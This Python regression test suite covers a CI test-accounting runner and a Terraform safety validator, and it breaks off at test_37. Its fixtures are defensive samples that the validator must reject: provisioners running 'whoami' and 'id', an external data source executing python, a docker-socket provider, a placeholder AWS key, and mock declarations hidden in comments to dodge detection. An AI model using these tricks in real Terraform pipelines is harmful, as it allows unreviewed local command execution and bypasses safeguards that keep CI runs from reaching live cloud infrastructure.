"""
Permanent Regression Test Suite for InfraFlow CI Reliability & Safety Helpers

Verifies:
1. Python precision test discovery and accounting runner (scripts/run-python-tests.py):
   - Nonzero discovery enforcement
   - Tests run vs discovered consistency
   - Accurate accounting of successful, failed, error, skip, xfail, and xpass outcomes
   - Absolute exit-code and JSON report agreement
   - Fail-closed behavior on empty suites, unexpected skips, unapproved expected failures
2. Structural Terraform Cloud-Free Safety Validator (scripts/validate-terraform-safety.py):
   - Per-file independent mock_provider enforcement (preventing masking across files)
   - Mandatory explicit command = plan per run block (rejecting omitted commands defaulting to apply)
   - Root-level test discovery and validation
   - Explicit rejection of unsupported JSON test files (.tftest.json)
   - Rejection of real-provider overrides and unapproved provider aliases
   - Cloud-free module resource, provider, and source containment
   - Live credential leakage detection
   - Zero test file rejection
"""

import os
import sys
import json
import shutil
import tempfile
import unittest
import subprocess
from pathlib import Path

# Add project root to sys.path to import helpers
REPO_ROOT = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(REPO_ROOT))

# Import helpers directly
import importlib.util

def load_module_from_path(name: str, path: Path):
    spec = importlib.util.spec_from_file_location(name, str(path))
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod

py_runner = load_module_from_path("run_python_tests", REPO_ROOT / "scripts" / "run-python-tests.py")
tf_safety = load_module_from_path("validate_terraform_safety", REPO_ROOT / "scripts" / "validate-terraform-safety.py")


class TestPythonTestRunnerAccounting(unittest.TestCase):
    """Regression tests for Python test discovery and precision accounting runner."""

    def setUp(self):
        self.tmp_dir_obj = tempfile.TemporaryDirectory()
        self.tmp_dir = Path(self.tmp_dir_obj.name)
        self.reports_dir = self.tmp_dir / "reports"

    def tearDown(self):
        self.tmp_dir_obj.cleanup()

    def _create_test_file(self, content: str, filename: str = "test_target.py") -> Path:
        test_dir = self.tmp_dir / "suite"
        test_dir.mkdir(parents=True, exist_ok=True)
        file_path = test_dir / filename
        file_path.write_text(content, encoding="utf-8")
        return test_dir

    def _read_report(self, py_ver: str = "3.12") -> dict:
        json_path = self.reports_dir / f"python-test-report-py{py_ver}.json"
        self.assertTrue(json_path.exists(), f"JSON report file {json_path} must exist")
        return json.loads(json_path.read_text(encoding="utf-8"))

    def test_01_normal_passing_test_succeeds(self):
        """Passing tests must report successful and exit 0."""
        content = (
            "import unittest\n"
            "class NormalPassTest(unittest.TestCase):\n"
            "    def test_ok(self):\n"
            "        self.assertTrue(True)\n"
        )
        test_dir = self._create_test_file(content, "test_pass.py")
        ec = py_runner.run_suite(str(test_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 0)
        self.assertTrue(report["successful"])
        self.assertEqual(report["discovered"], 1)
        self.assertEqual(report["tests_run"], 1)
        self.assertEqual(report["successful_tests"], 1)
        self.assertEqual(report["failures"], 0)
        self.assertEqual(report["errors"], 0)
        self.assertEqual(report["skipped"], 0)
        self.assertEqual(report["expected_failures"], 0)
        self.assertEqual(report["unexpected_successes"], 0)

    def test_02_skipped_test_fails_closed_and_not_counted_as_passed(self):
        """Skipped tests must be reported, must NOT be counted as passed, and must fail closed."""
        content = (
            "import unittest\n"
            "class SkipTest(unittest.TestCase):\n"
            "    @unittest.skip('intent skip')\n"
            "    def test_skip(self):\n"
            "        pass\n"
        )
        test_dir = self._create_test_file(content, "test_skip.py")
        ec = py_runner.run_suite(str(test_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 1)
        self.assertFalse(report["successful"])
        self.assertEqual(report["discovered"], 1)
        self.assertEqual(report["tests_run"], 1)
        self.assertEqual(report["successful_tests"], 0)
        self.assertEqual(report["skipped"], 1)

    def test_03_expected_failure_fails_closed(self):
        """Expected failures must be accounted for and fail closed without approved exception."""
        content = (
            "import unittest\n"
            "class XFailTest(unittest.TestCase):\n"
            "    @unittest.expectedFailure\n"
            "    def test_xfail(self):\n"
            "        self.assertTrue(False)\n"
        )
        test_dir = self._create_test_file(content, "test_xfail.py")
        ec = py_runner.run_suite(str(test_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 1)
        self.assertFalse(report["successful"])
        self.assertEqual(report["expected_failures"], 1)
        self.assertEqual(report["successful_tests"], 0)

    def test_04_unexpected_success_fails_closed(self):
        """Unexpected successes (@unittest.expectedFailure that passes) must fail closed."""
        content = (
            "import unittest\n"
            "class XPassTest(unittest.TestCase):\n"
            "    @unittest.expectedFailure\n"
            "    def test_xpass(self):\n"
            "        self.assertTrue(True)\n"
        )
        test_dir = self._create_test_file(content, "test_xpass.py")
        ec = py_runner.run_suite(str(test_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 1)
        self.assertFalse(report["successful"])
        self.assertEqual(report["unexpected_successes"], 1)
        self.assertEqual(report["successful_tests"], 0)

    def test_05_failed_assertion_fails_closed(self):
        """Failed assertion must increment failures and exit 1."""
        content = (
            "import unittest\n"
            "class FailTest(unittest.TestCase):\n"
            "    def test_fail(self):\n"
            "        self.assertEqual(1, 2)\n"
        )
        test_dir = self._create_test_file(content, "test_fail.py")
        ec = py_runner.run_suite(str(test_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 1)
        self.assertFalse(report["successful"])
        self.assertEqual(report["failures"], 1)
        self.assertEqual(report["successful_tests"], 0)

    def test_06_execution_error_fails_closed(self):
        """Unhandled exceptions must increment errors and exit 1."""
        content = (
            "import unittest\n"
            "class ErrorTest(unittest.TestCase):\n"
            "    def test_err(self):\n"
            "        raise RuntimeError('intentional execution error')\n"
        )
        test_dir = self._create_test_file(content, "test_err.py")
        ec = py_runner.run_suite(str(test_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 1)
        self.assertFalse(report["successful"])
        self.assertEqual(report["errors"], 1)
        self.assertEqual(report["successful_tests"], 0)

    def test_07_empty_suite_fails_closed(self):
        """Empty test directory must report discovered: 0, successful: False, and exit 1."""
        empty_dir = self.tmp_dir / "empty_dir"
        empty_dir.mkdir(parents=True, exist_ok=True)
        ec = py_runner.run_suite(str(empty_dir), str(self.reports_dir), "3.12")
        report = self._read_report("3.12")

        self.assertEqual(ec, 1)
        self.assertFalse(report["successful"])
        self.assertEqual(report["discovered"], 0)
        self.assertEqual(report["tests_run"], 0)

    def test_08_exit_code_and_json_agreement(self):
        """JSON report 'successful' field and process exit code must strictly agree."""
        # Check pass
        pass_dir = self._create_test_file(
            "import unittest\nclass T(unittest.TestCase):\n def test_p(self): pass\n",
            "test_agree_pass.py"
        )
        ec_pass = py_runner.run_suite(str(pass_dir), str(self.reports_dir), "pass_run")
        rep_pass = self._read_report("pass_run")
        self.assertEqual(ec_pass == 0, rep_pass["successful"] is True)

        # Check fail
        fail_dir = self.tmp_dir / "empty_fail"
        fail_dir.mkdir()
        ec_fail = py_runner.run_suite(str(fail_dir), str(self.reports_dir), "fail_run")
        rep_fail = self._read_report("fail_run")
        self.assertEqual(ec_fail == 0, rep_fail["successful"] is True)
        self.assertFalse(rep_fail["successful"])


class TestTerraformSafetyValidator(unittest.TestCase):
    """Regression tests for structural Terraform safety validator."""

    def setUp(self):
        self.tmp_dir_obj = tempfile.TemporaryDirectory()
        self.tmp_dir = Path(self.tmp_dir_obj.name)

    def tearDown(self):
        self.tmp_dir_obj.cleanup()

    def _setup_cloud_module(self, rel_path: str = "examples/aws-reference-module") -> Path:
        m_dir = self.tmp_dir / rel_path
        m_dir.mkdir(parents=True, exist_ok=True)
        (m_dir / "tests").mkdir(parents=True, exist_ok=True)
        (m_dir / "main.tf").write_text('provider "aws" {}\nresource "aws_s3_bucket" "b" {}\n')
        return m_dir

    def _setup_cloud_free_module(self, rel_path: str = "examples/cloud-free-module") -> Path:
        m_dir = self.tmp_dir / rel_path
        m_dir.mkdir(parents=True, exist_ok=True)
        (m_dir / "tests").mkdir(parents=True, exist_ok=True)
        (m_dir / "main.tf").write_text('resource "terraform_data" "d" {}\n')
        return m_dir

    def _validate(self, m_dir: Path, **kwargs):
        return tf_safety.validate_module(str(m_dir), repo_root=self.tmp_dir, **kwargs)

    def test_01_valid_cloud_module_succeeds(self):
        """Valid cloud module with mock provider and command = plan must pass validation."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify" {\n'
            '  command = plan\n'
            '  assert {\n'
            '    condition = true\n'
            '    error_message = "ok"\n'
            '  }\n'
            '}\n'
        )
        validated = self._validate(m_dir)
        self.assertEqual(len(validated), 1)

    def test_02_two_test_files_one_unmocked_fails_closed(self):
        """A valid test file must NOT mask an unmocked test file in the same module."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "ok.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "r1" { command = plan }\n'
        )
        (m_dir / "tests" / "bad.tftest.hcl").write_text(
            '# Missing mock provider!\nrun "r2" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("does not declare required mock_provider", str(ctx.exception))
        self.assertIn("bad.tftest.hcl", str(ctx.exception))

    def test_03_omitted_command_fails_closed(self):
        """Run block that omits command must be rejected (Terraform defaults to apply)."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "test_nocmd.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "test_without_command" {\n'
            '  # command omitted\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("omits 'command'", str(ctx.exception))

    def test_04_command_apply_fails_closed(self):
        """Run block specifying command = apply must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "test_apply.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "test_apply" {\n'
            '  command = apply\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("command = apply", str(ctx.exception))

    def test_05_root_level_unmocked_test_file_rejected(self):
        """Root-level test files discoverable by terraform test must be validated and rejected if unmocked."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "ok.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "r1" { command = plan }\n'
        )
        (m_dir / "root_test.tftest.hcl").write_text(
            '# Root level test without mock\nrun "r_root" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("root_test.tftest.hcl", str(ctx.exception))
        self.assertIn("does not declare required mock_provider", str(ctx.exception))

    def test_06_unsupported_json_test_file_rejected(self):
        """.tftest.json files must be explicitly rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "sample.tftest.json").write_text('{"run": []}')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("JSON test files (.tftest.json) are rejected", str(ctx.exception))

    def test_07_real_provider_override_rejected(self):
        """override_provider and real provider blocks in test files must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "test_override.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'override_provider "aws" {}\n'
            'run "r1" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("Real provider overrides and unapproved provider blocks are strictly prohibited", str(ctx.exception))

    def test_08_cloud_free_module_rejects_cloud_resources(self):
        """Cloud-free module declaring cloud resources must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text('resource "aws_s3_bucket" "leak" {}\n')
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares non-local resource type \"aws_s3_bucket\"", str(ctx.exception))

    def test_09_cloud_free_module_rejects_cloud_providers(self):
        """Cloud-free module declaring cloud providers must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text('provider "azurerm" {}\n')
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares unapproved provider \"azurerm\"", str(ctx.exception))

    def test_10_cloud_free_module_rejects_cloud_sources(self):
        """Cloud-free module requiring cloud provider sources must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text(
            'terraform {\n'
            '  required_providers {\n'
            '    google = {\n'
            '      source = "hashicorp/google"\n'
            '    }\n'
            '  }\n'
            '}\n'
        )
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("requires unapproved provider source \"hashicorp/google\"", str(ctx.exception))

    def test_11_zero_test_files_rejected(self):
        """Module with zero test files must be rejected."""
        m_dir = self._setup_cloud_free_module()
        # tests/ directory has no .tftest.hcl files
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("Zero test files (*.tftest.hcl) found", str(ctx.exception))

    def test_12_live_credentials_in_environment_rejected(self):
        """Populated cloud credential environment variables must halt execution."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "r1" { command = plan }\n'
        )
        old_val = os.environ.get("AWS_ACCESS_KEY_ID")
        try:
            os.environ["AWS_ACCESS_KEY_ID"] = "AKIA_MOCK_LEAK_TEST"
            with self.assertRaises(tf_safety.SafetyViolation) as ctx:
                self._validate(m_dir)
            self.assertIn("Credential environment variable 'AWS_ACCESS_KEY_ID' is populated", str(ctx.exception))
        finally:
            if old_val is not None:
                os.environ["AWS_ACCESS_KEY_ID"] = old_val
            else:
                os.environ.pop("AWS_ACCESS_KEY_ID", None)

    def test_13_mock_provider_in_block_comments_rejected(self):
        """Mock provider placed inside block comment /* ... */ must not satisfy validation."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            '/*\n'
            'mock_provider "aws" {\n'
            '}\n'
            '*/\n'
            'run "verify" {\n'
            '  command = plan\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("does not declare required mock_provider \"aws\"", str(ctx.exception))

    def test_14_mock_provider_in_multiline_string_rejected(self):
        """Mock provider placed inside heredoc multiline string must not satisfy validation."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'variables {\n'
            '  doc = <<-EOF\n'
            '  mock_provider "aws" {\n'
            '  }\n'
            '  EOF\n'
            '}\n'
            'run "verify" {\n'
            '  command = plan\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("does not declare required mock_provider \"aws\"", str(ctx.exception))

    def test_15_mock_provider_in_quoted_string_rejected(self):
        """Mock provider placed inside double-quoted string literal must not satisfy validation."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'variables {\n'
            '  dummy = "mock_provider \\"aws\\" {}"\n'
            '}\n'
            'run "verify" {\n'
            '  command = plan\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("does not declare required mock_provider \"aws\"", str(ctx.exception))

    def test_16_nested_cloud_resources_in_submodule_rejected(self):
        """Cloud-free module with nested subdirectory containing cloud resource must fail closed."""
        m_dir = self._setup_cloud_free_module()
        sub_dir = m_dir / "modules" / "sub_network"
        sub_dir.mkdir(parents=True, exist_ok=True)
        (sub_dir / "main.tf").write_text('resource "aws_vpc" "nested_leak" {}\n')
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares non-local resource type \"aws_vpc\"", str(ctx.exception))

    def test_17_terraform_json_declaring_cloud_resource_rejected(self):
        """Cloud-free module with .tf.json declaring cloud resource must be rejected."""
        m_dir = self._setup_cloud_free_module()
        json_content = {
            "resource": {
                "google_storage_bucket": {
                    "leak": {
                        "name": "unapproved-bucket"
                    }
                }
            }
        }
        (m_dir / "infra.tf.json").write_text(json.dumps(json_content))
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares non-local resource type \"google_storage_bucket\"", str(ctx.exception))

    def test_18_cloud_data_source_in_hcl_rejected(self):
        """Cloud-free module declaring cloud data source in .tf must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "data.tf").write_text('data "aws_s3_bucket" "remote" { bucket = "b" }\n')
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares cloud data source \"aws_s3_bucket\"", str(ctx.exception))

    def test_19_cloud_data_source_in_tf_json_rejected(self):
        """Cloud-free module declaring cloud data source in .tf.json must be rejected."""
        m_dir = self._setup_cloud_free_module()
        json_content = {
            "data": {
                "azurerm_resource_group": {
                    "rg": {
                        "name": "remote-rg"
                    }
                }
            }
        }
        (m_dir / "data.tf.json").write_text(json.dumps(json_content))
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares cloud data source \"azurerm_resource_group\"", str(ctx.exception))

    def test_20_unapproved_external_module_source_in_hcl_rejected(self):
        """Cloud-free module referencing registry or external git module must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "modules.tf").write_text(
            'module "vpc" {\n'
            '  source = "terraform-aws-modules/vpc/aws"\n'
            '}\n'
        )
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("unapproved external module source \"terraform-aws-modules/vpc/aws\"", str(ctx.exception))

    def test_21_unapproved_git_module_source_in_tf_json_rejected(self):
        """Cloud-free module referencing git module in .tf.json must be rejected."""
        m_dir = self._setup_cloud_free_module()
        json_content = {
            "module": {
                "network": {
                    "source": "git::https://github.com/terraform-aws-modules/terraform-aws-vpc.git"
                }
            }
        }
        (m_dir / "modules.tf.json").write_text(json.dumps(json_content))
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("unapproved external module source \"git::https://github.com/terraform-aws-modules/terraform-aws-vpc.git\"", str(ctx.exception))

    def test_22_unknown_module_path_rejected_by_default(self):
        """Unrecognized/unapproved module path must be rejected by default (never assumed cloud-free)."""
        unknown_dir = self.tmp_dir / "unapproved-infrastructure-module"
        unknown_dir.mkdir(parents=True, exist_ok=True)
        (unknown_dir / "main.tf").write_text('resource "terraform_data" "ok" {}\n')
        (unknown_dir / "tests").mkdir()
        (unknown_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(unknown_dir)
        self.assertIn("Unrecognized or unapproved module path 'unapproved-infrastructure-module'", str(ctx.exception))
        self.assertIn("Platform safety policy rejects arbitrary or unapproved module paths by default", str(ctx.exception))

    def test_23_valid_cloud_free_module_with_local_module_and_json_succeeds(self):
        """Valid cloud-free module declaring local relative module and .tf.json passes."""
        m_dir = self._setup_cloud_free_module()
        sub_dir = m_dir / "modules" / "local_sub"
        sub_dir.mkdir(parents=True, exist_ok=True)
        (sub_dir / "main.tf").write_text('resource "terraform_data" "nested" {}\n')

        (m_dir / "modules.tf").write_text(
            'module "sub" {\n'
            '  source = "./modules/local_sub"\n'
            '}\n'
        )
        (m_dir / "extra.tf.json").write_text(json.dumps({
            "resource": {
                "terraform_data": {
                    "json_extra": {}
                }
            }
        }))
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')

        validated = self._validate(m_dir)
        self.assertEqual(len(validated), 1)

    def test_24_run_block_with_command_plan_in_comment_fails_closed(self):
        """Run block where command = plan is commented out must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify" {\n'
            '  # command = plan\n'
            '  command = apply\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("command = apply", str(ctx.exception))

    def test_25_cloud_free_run_omitted_command_fails_closed(self):
        """Cloud-free module run block omitting command must be rejected (Terraform defaults to apply)."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "tests" / "unit.tftest.hcl").write_text(
            'run "test_no_command" {\n'
            '  # command is omitted\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("omits 'command'", str(ctx.exception))
        self.assertIn("All runs in both cloud and cloud-free modules must explicitly state 'command = plan'", str(ctx.exception))

    def test_26_cloud_free_run_command_apply_fails_closed(self):
        """Cloud-free module run block specifying command = apply must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "tests" / "unit.tftest.hcl").write_text(
            'run "test_apply" {\n'
            '  command = apply\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("command = apply", str(ctx.exception))
        self.assertIn("Non-plan executions are strictly forbidden in CI", str(ctx.exception))

    def test_27_null_resource_with_local_exec_rejected(self):
        """Cloud-free module containing null_resource with local-exec provisioner must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text(
            'resource "null_resource" "exec" {\n'
            '  provisioner "local-exec" {\n'
            '    command = "echo unsafe"\n'
            '  }\n'
            '}\n'
        )
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("defines provisioner \"local-exec\"", str(ctx.exception))
        self.assertIn("Provisioners (local-exec, remote-exec, file) are strictly forbidden in CI modules", str(ctx.exception))

    def test_28_terraform_data_with_provisioner_rejected(self):
        """Cloud-free module containing terraform_data with provisioner (HCL and JSON) must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text(
            'resource "terraform_data" "remote" {\n'
            '  provisioner "remote-exec" {\n'
            '    inline = ["whoami"]\n'
            '  }\n'
            '}\n'
        )
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("defines provisioner \"remote-exec\"", str(ctx.exception))

        # Also test .tf.json provisioner rejection
        (m_dir / "main.tf").write_text('resource "terraform_data" "clean" {}\n')
        json_content = {
            "resource": {
                "terraform_data": {
                    "pwn": {
                        "provisioner": {
                            "local-exec": {
                                "command": "id"
                            }
                        }
                    }
                }
            }
        }
        (m_dir / "prov.tf.json").write_text(json.dumps(json_content))
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("defines provisioner", str(ctx.exception))

    def test_29_cloud_test_providers_mapped_to_real_alias_rejected(self):
        """Cloud test file mapping run providers to an unmocked real provider alias must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "test_alias.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify" {\n'
            '  command = plan\n'
            '  providers = {\n'
            '    aws = aws.production\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("maps provider \"aws\" to unapproved or real configuration \"aws.production\"", str(ctx.exception))
        self.assertIn("Mocked providers cannot be bypassed via aliases", str(ctx.exception))

    def test_30_cloud_test_unapproved_provider_alias_rejected(self):
        """Cloud test file mapping run providers to an unapproved target provider must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "test_unapproved.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify" {\n'
            '  command = plan\n'
            '  providers = {\n'
            '    aws = google\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("maps provider \"aws\" to unapproved or real configuration \"google\"", str(ctx.exception))

    def test_31_cloud_test_unvalidated_alternate_module_rejected(self):
        """Cloud test run specifying unapproved external module source must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "tests" / "test_ext_mod.tftest.hcl").write_text(
            'mock_provider "aws" {}\n'
            'run "verify" {\n'
            '  command = plan\n'
            '  module {\n'
            '    source = "terraform-aws-modules/vpc/aws"\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("specifies unapproved external module target \"terraform-aws-modules/vpc/aws\"", str(ctx.exception))
        self.assertIn("Only local verified module targets within the approved module boundary are permitted", str(ctx.exception))

    def test_32_cloud_free_test_registry_module_rejected(self):
        """Cloud-free test run targeting external registry module must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "tests" / "test_registry.tftest.hcl").write_text(
            'run "verify" {\n'
            '  command = plan\n'
            '  module {\n'
            '    source = "hashicorp/consul/aws"\n'
            '  }\n'
            '}\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("specifies unapproved external module source \"hashicorp/consul/aws\"", str(ctx.exception))
        self.assertIn("Only local verified modules are permitted", str(ctx.exception))

    def test_33_unapproved_provider_block_rejected(self):
        """Cloud-free module declaring unapproved provider block (docker/vault) must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text(
            'provider "docker" {\n'
            '  host = "unix:///var/run/docker.sock"\n'
            '}\n'
        )
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("declares unapproved provider \"docker\"", str(ctx.exception))
        self.assertIn("Cloud-free modules are restricted to approved local providers", str(ctx.exception))

    def test_34_unapproved_provider_source_hcl_and_json_rejected(self):
        """Cloud-free module requiring unapproved provider sources in HCL or JSON must be rejected."""
        m_dir = self._setup_cloud_free_module()
        (m_dir / "main.tf").write_text(
            'terraform {\n'
            '  required_providers {\n'
            '    vault = {\n'
            '      source = "hashicorp/vault"\n'
            '    }\n'
            '  }\n'
            '}\n'
        )
        (m_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("requires unapproved provider source \"hashicorp/vault\"", str(ctx.exception))

        # Reset main.tf to valid
        (m_dir / "main.tf").write_text('resource "terraform_data" "d" {}\n')
        # Test .tf.json with unapproved provider source
        json_req = {
            "terraform": {
                "required_providers": {
                    "kubernetes": {
                        "source": "hashicorp/kubernetes"
                    }
                }
            }
        }
        (m_dir / "prov.tf.json").write_text(json.dumps(json_req))
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("requires unapproved provider source \"hashicorp/kubernetes\"", str(ctx.exception))

    def test_35_external_dir_with_approved_basename_rejected(self):
        """Arbitrary external directory using an approved basename must be rejected by default."""
        # 1. Directory outside repo_root entirely
        outside_tmp = Path(tempfile.mkdtemp())
        outside_dir = outside_tmp / "aws-reference-module"
        outside_dir.mkdir(parents=True, exist_ok=True)
        (outside_dir / "main.tf").write_text('resource "terraform_data" "d" {}\n')
        (outside_dir / "tests").mkdir()
        (outside_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        try:
            with self.assertRaises(tf_safety.SafetyViolation) as ctx:
                self._validate(outside_dir)
            self.assertIn("is outside repository root", str(ctx.exception))
        finally:
            shutil.rmtree(outside_tmp, ignore_errors=True)

        # 2. Directory inside repo_root with approved basename but unapproved relative path
        nested_dir = self.tmp_dir / "nested" / "unapproved" / "aws-reference-module"
        nested_dir.mkdir(parents=True, exist_ok=True)
        (nested_dir / "main.tf").write_text('resource "terraform_data" "d" {}\n')
        (nested_dir / "tests").mkdir()
        (nested_dir / "tests" / "unit.tftest.hcl").write_text('run "r1" { command = plan }\n')
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(nested_dir)
        self.assertIn("Unrecognized or unapproved module path", str(ctx.exception))
        self.assertIn("Basename matching is prohibited", str(ctx.exception))

    def test_36_external_data_source_in_root_hcl_rejected(self):
        """Root-level HCL declaring data 'external' in a cloud module must be rejected."""
        m_dir = self._setup_cloud_module()
        (m_dir / "external.tf").write_text(
            'data "external" "script" {\n'
            '  program = ["python3", "-c", "import sys; sys.exit(0)"]\n'
            '}\n'
        )
        (m_dir / "tests" / "s3_test.tftest.hcl").write_text(
            'mock_provider "aws" {}\nrun "verify" { command = plan }\n'
        )
        with self.assertRaises(tf_safety.SafetyViolation) as ctx:
            self._validate(m_dir)
        self.assertIn("External Data Source Violation", str(ctx.exception))
        self.assertIn("data \"external\" allows arbitrary local process execution and is strictly prohibited", str(ctx.exception))

    def test_37_external_data_source_in_tf_json_rejected(self):
